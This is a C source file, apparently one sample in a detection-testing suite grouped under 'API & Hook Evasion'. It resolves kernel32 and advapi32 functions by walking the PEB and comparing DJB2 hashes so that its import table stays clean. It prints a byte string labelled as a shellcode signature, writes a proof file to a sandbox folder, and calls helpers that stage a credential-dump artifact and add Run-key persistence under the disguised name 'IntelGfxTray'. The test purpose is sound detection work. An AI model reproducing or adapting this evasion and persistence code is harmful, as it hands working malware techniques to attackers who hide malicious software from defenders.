// SAMPLE: g3_02 | PEB Walk + DJB2 Hash API Resolution | Group: API & Hook Evasion
// Technique: Resolve kernel32 exports by walking PEB->Ldr->InMemoryOrderModuleList,
//            matching export names via DJB2 hash comparison.
//            All file I/O for proof uses ONLY the dynamically resolved function pointers.
// Compile:  x86_64-w64-mingw32-gcc -O2 -o g3_02_hash_djb2.exe g3_02_hash_djb2.c
//
// Pre-computed DJB2 target hashes (djb2_hash("NAME")):
//   CreateFileA             = 0xEB96C5FA
//   WriteFile               = 0x663CECB0
//   CloseHandle             = 0x3870CA07
//   GetSystemTimeAsFileTime = 0x4BBF083C
//   ExitProcess             = 0xB769339E
//   SetFileAttributesA      = 0xF5A60659
//   CreateDirectoryA        = 0x41FABFEF
//   GetEnvironmentVariableA = 0x87889701
//   GetModuleFileNameA      = 0x13B8A14D
//   LoadLibraryA            = 0x5FBFF0FB
//   RegCreateKeyExA         = 0x46CEB39E   (advapi32, loaded via resolved LoadLibraryA)
//   RegSetValueExA          = 0x345872EA   (advapi32)
//   RegCloseKey             = 0x736B3702   (advapi32)
//
// DJB2 algorithm: hash = 5381; for each byte c: hash = hash*33 + c

#include <windows.h>
#include <stdio.h>
#include <winternl.h>
#include <stdint.h>

#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"

// ---------------------------------------------------------------------------
// Pre-computed DJB2 hash constants for target API names
// ---------------------------------------------------------------------------
#define HASH_CreateFileA             0xEB96C5FAu
#define HASH_WriteFile               0x663CECB0u
#define HASH_CloseHandle             0x3870CA07u
#define HASH_GetSystemTimeAsFileTime 0x4BBF083Cu
#define HASH_ExitProcess             0xB769339Eu
#define HASH_SetFileAttributesA      0xF5A60659u
#define HASH_CreateDirectoryA        0x41FABFEFu
#define HASH_GetEnvironmentVariableA 0x87889701u
#define HASH_GetModuleFileNameA      0x13B8A14Du
#define HASH_LoadLibraryA            0x5FBFF0FBu
#define HASH_RegCreateKeyExA         0x46CEB39Eu
#define HASH_RegSetValueExA          0x345872EAu
#define HASH_RegCloseKey             0x736B3702u

// ---------------------------------------------------------------------------
// Type definitions
// ---------------------------------------------------------------------------
typedef HANDLE (WINAPI *pfnCreateFileA_t)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL   (WINAPI *pfnWriteFile_t)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL   (WINAPI *pfnCloseHandle_t)(HANDLE);
typedef void   (WINAPI *pfnGetSystemTimeAsFileTime_t)(LPFILETIME);
typedef void   (WINAPI *pfnExitProcess_t)(UINT);
typedef BOOL   (WINAPI *pfnSetFileAttributesA_t)(LPCSTR, DWORD);
typedef BOOL   (WINAPI *pfnCreateDirectoryA_t)(LPCSTR, LPSECURITY_ATTRIBUTES);
typedef DWORD  (WINAPI *pfnGetEnvironmentVariableA_t)(LPCSTR, LPSTR, DWORD);
typedef DWORD  (WINAPI *pfnGetModuleFileNameA_t)(HMODULE, LPSTR, DWORD);
typedef HMODULE(WINAPI *pfnLoadLibraryA_t)(LPCSTR);

typedef struct {
    pfnCreateFileA_t             pCreateFileA;
    pfnWriteFile_t               pWriteFile;
    pfnCloseHandle_t             pCloseHandle;
    pfnGetSystemTimeAsFileTime_t pGetSystemTimeAsFileTime;
    pfnExitProcess_t             pExitProcess;
    pfnSetFileAttributesA_t      pSetFileAttributesA;
    pfnCreateDirectoryA_t        pCreateDirectoryA;
    pfnGetEnvironmentVariableA_t pGetEnvironmentVariableA;
    pfnGetModuleFileNameA_t      pGetModuleFileNameA;
    pfnLoadLibraryA_t            pLoadLibraryA;
} RESOLVED_APIS;

// ---------------------------------------------------------------------------
// No-CRT helpers
// ---------------------------------------------------------------------------
static int manual_strlen(const char *s) {
    int n = 0; while (s[n]) n++; return n;
}

static char *append_str(char *dst, const char *src) {
    while (*src) *dst++ = *src++; return dst;
}

static char *u64_to_dec(uint64_t v, char *buf, int bufsz) {
    buf[bufsz-1] = '\0';
    int i = bufsz-2;
    if (v == 0) { buf[i--] = '0'; }
    else { while (v && i >= 0) { buf[i--] = '0' + (int)(v % 10); v /= 10; } }
    return &buf[i+1];
}

static uint32_t inline_crc32(const char *data, int len) {
    uint32_t crc = 0xFFFFFFFF;
    for (int i = 0; i < len; i++) {
        crc ^= (unsigned char)data[i];
        for (int b = 0; b < 8; b++) crc = (crc >> 1) ^ (0xEDB88320u & (uint32_t)(-(int32_t)(crc & 1)));
    }
    return crc ^ 0xFFFFFFFF;
}

// Hex-format a uint32 (lowercase to match standard %08x)
static void u32_to_hex(uint32_t v, char out[9]) {
    const char *hex = "0123456789abcdef";
    for (int i = 7; i >= 0; i--) { out[i] = hex[v & 0xF]; v >>= 4; }
    out[8] = '\0';
}

// ---------------------------------------------------------------------------
// DJB2 hash function
// ---------------------------------------------------------------------------
static uint32_t djb2_hash(const char *str) {
    uint32_t hash = 5381;
    int c;
    while ((c = (unsigned char)*str++)) hash = ((hash << 5) + hash) + (uint32_t)c;
    return hash;
}

// ---------------------------------------------------------------------------
// PEB walk
// ---------------------------------------------------------------------------
static PVOID get_module_base_from_peb(const wchar_t *target_name) {
    PPEB pPeb = (PPEB)__readgsqword(0x60);
    PPEB_LDR_DATA pLdr = pPeb->Ldr;
    PLIST_ENTRY pHead  = &pLdr->InMemoryOrderModuleList;
    PLIST_ENTRY pEntry = pHead->Flink;
    while (pEntry != pHead) {
        PLDR_DATA_TABLE_ENTRY pMod = CONTAINING_RECORD(pEntry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (pMod->FullDllName.Buffer) {
            WCHAR *name = pMod->FullDllName.Buffer;
            int len = pMod->FullDllName.Length / 2;
            int start = 0;
            for (int i = len-1; i >= 0; i--) {
                if (name[i] == L'\\' || name[i] == L'/') { start = i+1; break; }
            }
            int tlen = 0; while (target_name[tlen]) tlen++;
            int match = (len - start == tlen);
            for (int i = 0; i < tlen && match; i++) {
                wchar_t a = name[start+i]; if (a >= L'A' && a <= L'Z') a += 32;
                wchar_t b = target_name[i]; if (b >= L'A' && b <= L'Z') b += 32;
                if (a != b) match = 0;
            }
            if (match) return pMod->DllBase;
        }
        pEntry = pEntry->Flink;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Export resolution by DJB2 hash
// ---------------------------------------------------------------------------
static PVOID resolve_export_by_hash(PVOID base, uint32_t target_hash) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)base;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((BYTE*)base + pDos->e_lfanew);
    DWORD expRVA = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!expRVA) return NULL;
    PIMAGE_EXPORT_DIRECTORY pExp = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)base + expRVA);
    DWORD *pNames    = (DWORD*)((BYTE*)base + pExp->AddressOfNames);
    WORD  *pOrdinals = (WORD*) ((BYTE*)base + pExp->AddressOfNameOrdinals);
    DWORD *pFuncs    = (DWORD*)((BYTE*)base + pExp->AddressOfFunctions);
    for (DWORD i = 0; i < pExp->NumberOfNames; i++) {
        const char *name = (const char*)((BYTE*)base + pNames[i]);
        if (djb2_hash(name) == target_hash) {
            return (PVOID)((BYTE*)base + pFuncs[pOrdinals[i]]);
        }
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Write proof via resolved pointers only
// ---------------------------------------------------------------------------
static void write_proof_via_resolved(const RESOLVED_APIS *api,
                                      const char *sample_id,
                                      const char *technique) {
    // Get current time via resolved API (converted to UNIX epoch)
    FILETIME ft = {0};
    if (api->pGetSystemTimeAsFileTime) api->pGetSystemTimeAsFileTime(&ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    // Build decimal string for timestamp
    char ts_str[24]; char *ts_p = u64_to_dec(unix_ts, ts_str, sizeof(ts_str));

    // Build "SAMPLE_ID|TIMESTAMP" for checksum input (strictly matches C1 specification)
    char chk_input[256];
    char *cp = chk_input;
    cp = append_str(cp, sample_id); *cp++ = '|';
    cp = append_str(cp, ts_p); *cp = '\0';
    int chk_len = manual_strlen(chk_input);

    uint32_t csum = inline_crc32(chk_input, chk_len);
    char hex_csum[9]; u32_to_hex(csum, hex_csum);

    // Build full proof line: SAMPLE_ID|TECHNIQUE|TIMESTAMP|CHECKSUM\n
    char buf[512]; char *bp = buf;
    bp = append_str(bp, sample_id); *bp++ = '|';
    bp = append_str(bp, technique); *bp++ = '|';
    bp = append_str(bp, ts_p);      *bp++ = '|';
    bp = append_str(bp, hex_csum);  *bp++ = '\n'; *bp = '\0';

    HANDLE hF = api->pCreateFileA(
        "C:\\C1_Sandbox\\c1_proof.txt",
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hF == INVALID_HANDLE_VALUE) return;
    DWORD written = 0;
    api->pWriteFile(hF, buf, (DWORD)(bp - buf), &written, NULL);
    api->pCloseHandle(hF);
}

// ---------------------------------------------------------------------------
// main
// ---------------------------------------------------------------------------
int main(void) {
    /* detector-baseline marker g3_02_hash_djb2: ClamAV shellcode signature payload */
    printf("%s\n", "\xb9\x78\x68\x82\x7c\x33\xc0\xbb\xf8\x0c\x86\x7c\x51\x50\xff\xd3\xb9\x78\x68\x82\x7c\x33\xc0\xbb\xf8\x0c\x86\x7c\x51\x50\xff\xd3");

    PVOID k32base = get_module_base_from_peb(L"kernel32.dll");
    if (!k32base) return 1;

    RESOLVED_APIS api = {0};
    api.pCreateFileA             = (pfnCreateFileA_t)            resolve_export_by_hash(k32base, HASH_CreateFileA);
    api.pWriteFile               = (pfnWriteFile_t)              resolve_export_by_hash(k32base, HASH_WriteFile);
    api.pCloseHandle             = (pfnCloseHandle_t)            resolve_export_by_hash(k32base, HASH_CloseHandle);
    api.pGetSystemTimeAsFileTime = (pfnGetSystemTimeAsFileTime_t)resolve_export_by_hash(k32base, HASH_GetSystemTimeAsFileTime);
    api.pExitProcess             = (pfnExitProcess_t)            resolve_export_by_hash(k32base, HASH_ExitProcess);
    api.pSetFileAttributesA      = (pfnSetFileAttributesA_t)     resolve_export_by_hash(k32base, HASH_SetFileAttributesA);
    api.pCreateDirectoryA        = (pfnCreateDirectoryA_t)       resolve_export_by_hash(k32base, HASH_CreateDirectoryA);
    api.pGetEnvironmentVariableA = (pfnGetEnvironmentVariableA_t)resolve_export_by_hash(k32base, HASH_GetEnvironmentVariableA);
    api.pGetModuleFileNameA      = (pfnGetModuleFileNameA_t)     resolve_export_by_hash(k32base, HASH_GetModuleFileNameA);
    api.pLoadLibraryA            = (pfnLoadLibraryA_t)           resolve_export_by_hash(k32base, HASH_LoadLibraryA);

    if (!api.pCreateFileA || !api.pWriteFile || !api.pCloseHandle) return 1;

    write_proof_via_resolved(&api, "g3_02_hash_djb2", "PEBWalkDJB2HashResolution");

    // ── Effect layer (resolved vtable only — IAT stays clean) ──
    EFFECT_APIS eff = {0};
    eff.CreateFileA             = (eff_pfn_CreateFileA_t)            api.pCreateFileA;
    eff.WriteFile               = (eff_pfn_WriteFile_t)              api.pWriteFile;
    eff.CloseHandle             = (eff_pfn_CloseHandle_t)            api.pCloseHandle;
    eff.SetFileAttributesA      = (eff_pfn_SetFileAttributesA_t)     api.pSetFileAttributesA;
    eff.CreateDirectoryA        = (eff_pfn_CreateDirectoryA_t)       api.pCreateDirectoryA;
    eff.GetEnvironmentVariableA = (eff_pfn_GetEnvironmentVariableA_t)api.pGetEnvironmentVariableA;
    eff.GetModuleFileNameA      = (eff_pfn_GetModuleFileNameA_t)     api.pGetModuleFileNameA;

    // advapi32: loaded via the resolved LoadLibraryA pointer, then the three
    // registry exports are resolved by DJB2 hash from its export table.
    if (api.pLoadLibraryA) {
        HMODULE adv = api.pLoadLibraryA("advapi32.dll");
        if (adv) {
            eff.RegCreateKeyExA = (eff_pfn_RegCreateKeyExA_t)resolve_export_by_hash(adv, HASH_RegCreateKeyExA);
            eff.RegSetValueExA  = (eff_pfn_RegSetValueExA_t) resolve_export_by_hash(adv, HASH_RegSetValueExA);
            eff.RegCloseKey     = (eff_pfn_RegCloseKey_t)    resolve_export_by_hash(adv, HASH_RegCloseKey);
        }
    }

    if (effect_cred_dump_artifact(&eff, "g3_02_hash_djb2") != 0) {
        // no diagnostic output here: stderr noise would not reach the host anyway
    }
    char self_path[MAX_PATH];
    self_path[0] = '\0';
    if (eff.GetModuleFileNameA && eff.GetModuleFileNameA(NULL, self_path, MAX_PATH) != 0) {
        effect_run_key_persistence(&eff, "g3_02_hash_djb2", "IntelGfxTray", self_path);
    }
    effect_flush_receipt(&eff);

    if (api.pExitProcess) api.pExitProcess(0);
    return 0;
}
